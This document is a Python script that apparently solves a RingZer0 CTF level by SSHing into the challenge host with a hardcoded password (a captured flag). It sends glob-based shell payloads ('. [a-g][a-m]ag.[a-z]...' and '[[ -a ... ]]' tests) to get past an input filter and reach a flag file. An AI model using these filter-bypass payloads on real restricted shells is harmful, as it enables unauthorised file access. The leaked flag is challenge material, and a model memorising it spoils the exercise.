#!/usr/bin/env python3
import os
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until(chan, timeout=5.0):
    end = time.time() + timeout
    buf = []
    while time.time() < end:
        while chan.recv_ready():
            buf.append(chan.recv(8192).decode("utf-8", "replace"))
            if "Your input:" in "".join(buf):
                return "".join(buf)
        time.sleep(0.05)
    return "".join(buf)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "source-semantics")
    print(f"NONCE={nonce}")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=200, height=80)
    read_until(chan, 8.0)
    payloads = [
        ". [a-g][a-m]ag.[a-z][a-z][a-z]",
        ". ./[a-g][a-m]ag.[a-z][a-z][a-z]",
        ". [A-Z][A-Z][A-Z][A-Z]-[A-Za-z0-9-_.][A-Za-z0-9-_.][A-Za-z0-9-_.]",
        "[[ -a [a-g][a-m]ag.[a-z][a-z][a-z] ]]",
        "[[ -x [a-g][a-m]ag.[a-z][a-z][a-z] ]]",
        "[[ [a-g][a-m]ag.[a-z][a-z][a-z] -nt . ]]",
    ]
    for payload in payloads:
        chan.sendall(payload + "\n")
        out = read_until(chan, 5.0)
        print(f"PAYLOAD={payload!r} OUT={out.replace(chr(13), '').replace(chr(10), '|')[:700]}")
    chan.close()
    client.close()
    print(f"NONCE_ECHO={nonce}")


if __name__ == "__main__":
    main()
